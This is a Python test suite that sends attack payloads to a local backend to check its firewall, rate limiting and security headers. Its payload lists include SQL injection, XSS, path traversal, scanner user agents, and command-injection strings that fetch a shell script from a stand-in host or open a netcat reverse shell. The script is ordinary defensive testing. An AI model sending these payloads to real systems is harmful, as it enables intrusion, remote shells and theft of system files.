"""
Security test script to verify firewall and protection features.

Run this script to test SQL injection, XSS, rate limiting, and other security features.
"""

import requests
import time
from typing import Dict, List

BASE_URL = "http://localhost:8000"

def test_sql_injection():
    """Test SQL injection detection."""
    print("\n=== Testing SQL Injection Detection ===")
    
    payloads = [
        "1' OR '1'='1",
        "admin' --",
        "1; DROP TABLE users",
        "1 UNION SELECT * FROM users",
        "' OR 1=1 --"
    ]
    
    for payload in payloads:
        try:
            response = requests.get(f"{BASE_URL}/api/leads", params={"q": payload})
            if response.status_code == 403:
                print(f"✅ BLOCKED: {payload}")
            else:
                print(f"❌ NOT BLOCKED: {payload} (Status: {response.status_code})")
        except Exception as e:
            print(f"❌ ERROR: {payload} - {str(e)}")

def test_xss_attacks():
    """Test XSS attack detection."""
    print("\n=== Testing XSS Attack Detection ===")
    
    payloads = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert('xss')>",
        "<iframe src='javascript:alert(1)'>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>"
    ]
    
    for payload in payloads:
        try:
            response = requests.get(f"{BASE_URL}/api/leads", params={"search": payload})
            if response.status_code == 403:
                print(f"✅ BLOCKED: {payload[:50]}")
            else:
                print(f"❌ NOT BLOCKED: {payload[:50]} (Status: {response.status_code})")
        except Exception as e:
            print(f"❌ ERROR: {str(e)}")

def test_path_traversal():
    """Test path traversal detection."""
    print("\n=== Testing Path Traversal Detection ===")
    
    paths = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32",
        "%2e%2e%2f%2e%2e%2f",
        "....//....//....//etc/passwd"
    ]
    
    for path in paths:
        try:
            response = requests.get(f"{BASE_URL}/api/leads/{path}")
            if response.status_code == 403:
                print(f"✅ BLOCKED: {path}")
            else:
                print(f"❌ NOT BLOCKED: {path} (Status: {response.status_code})")
        except Exception as e:
            print(f"❌ ERROR: {str(e)}")

def test_rate_limiting():
    """Test rate limiting."""
    print("\n=== Testing Rate Limiting ===")
    print("Sending 110 requests (limit is 100 per minute)...")
    
    blocked_count = 0
    success_count = 0
    
    for i in range(110):
        try:
            response = requests.get(f"{BASE_URL}/health")
            if response.status_code == 429:
                blocked_count += 1
            else:
                success_count += 1
        except Exception as e:
            print(f"❌ ERROR: {str(e)}")
    
    print(f"✅ Successful: {success_count}")
    print(f"🚫 Rate Limited: {blocked_count}")
    
    if blocked_count >= 10:
        print("✅ Rate limiting is working correctly!")
    else:
        print("❌ Rate limiting may not be working properly")

def test_security_headers(endpoint="/health"):
    """Test security headers presence."""
    print("\n=== Testing Security Headers ===")
    
    expected_headers = {
        "X-Frame-Options": "DENY",
        "X-Content-Type-Options": "nosniff",
        "X-XSS-Protection": "1; mode=block",
        "Referrer-Policy": "strict-origin-when-cross-origin",
        "Content-Security-Policy": "default-src 'self'",
        "Strict-Transport-Security": "max-age=31536000",
    }
    
    try:
        response = requests.get(f"{BASE_URL}{endpoint}")
        headers = response.headers
        
        for header, expected_value in expected_headers.items():
            if header in headers:
                actual_value = headers[header]
                if expected_value in actual_value:
                    print(f"✅ {header}: Present")
                else:
                    print(f"⚠️  {header}: Present but value mismatch")
            else:
                print(f"❌ {header}: Missing")
    except Exception as e:
        print(f"❌ ERROR: {str(e)}")

def test_malicious_user_agents():
    """Test malicious user agent blocking."""
    print("\n=== Testing Malicious User Agent Blocking ===")
    
    malicious_agents = [
        "sqlmap/1.0",
        "nikto/2.1.6",
        "Metasploit/6.0",
        "havij",
        "acunetix"
    ]
    
    for agent in malicious_agents:
        try:
            response = requests.get(
                f"{BASE_URL}/api/leads",
                headers={"User-Agent": agent}
            )
            if response.status_code == 403:
                print(f"✅ BLOCKED: {agent}")
            else:
                print(f"❌ NOT BLOCKED: {agent} (Status: {response.status_code})")
        except Exception as e:
            print(f"❌ ERROR: {str(e)}")

def test_command_injection():
    """Test command injection detection."""
    print("\n=== Testing Command Injection Detection ===")
    
    payloads = [
        "; ls -la",
        "| cat /etc/passwd",
        "&& wget http://evil.com/shell.sh",
        "`nc -e /bin/sh attacker.com 4444`",
        "$(curl http://evil.com)"
    ]
    
    for payload in payloads:
        try:
            response = requests.get(f"{BASE_URL}/api/leads", params={"cmd": payload})
            if response.status_code == 403:
                print(f"✅ BLOCKED: {payload[:50]}")
            else:
                print(f"❌ NOT BLOCKED: {payload[:50]} (Status: {response.status_code})")
        except Exception as e:
            print(f"❌ ERROR: {str(e)}")

def test_health_endpoint():
    """Test that health endpoint is accessible."""
    print("\n=== Testing Health Endpoint ===")
    
    try:
        response = requests.get(f"{BASE_URL}/health")
        if response.status_code == 200:
            print(f"✅ Health endpoint accessible: {response.json()}")
        else:
            print(f"❌ Health endpoint failed: Status {response.status_code}")
    except Exception as e:
        print(f"❌ ERROR: {str(e)}")

def run_all_tests():
    """Run all security tests."""
    print("=" * 70)
    print("TRIVERSE SOLUTIONS LEADGEN - SECURITY TEST SUITE")
    print("=" * 70)
    
    # Check if server is running
    try:
        response = requests.get(f"{BASE_URL}/health", timeout=5)
        if response.status_code == 200:
            print("✅ Server is running")
        else:
            print("⚠️  Server responded but with unexpected status")
    except requests.exceptions.ConnectionError:
        print("❌ ERROR: Cannot connect to server")
        print(f"   Make sure the backend is running at {BASE_URL}")
        return
    except Exception as e:
        print(f"❌ ERROR: {str(e)}")
        return
    
    # Run tests
    test_health_endpoint()
    test_security_headers()
    test_sql_injection()
    test_xss_attacks()
    test_path_traversal()
    test_command_injection()
    test_malicious_user_agents()
    
    # Rate limiting test (optional, takes time)
    print("\n⚠️  Rate limiting test will send 110 requests")
    response = input("Run rate limiting test? (y/n): ")
    if response.lower() == 'y':
        test_rate_limiting()
    else:
        print("⏭️  Skipped rate limiting test")
    
    print("\n" + "=" * 70)
    print("SECURITY TEST SUITE COMPLETED")
    print("=" * 70)
    print("\n📊 Review the results above to ensure all protections are working.")
    print("✅ = Protection working correctly")
    print("❌ = Protection may need attention")
    print("⚠️  = Warning or informational message")

if __name__ == "__main__":
    run_all_tests()
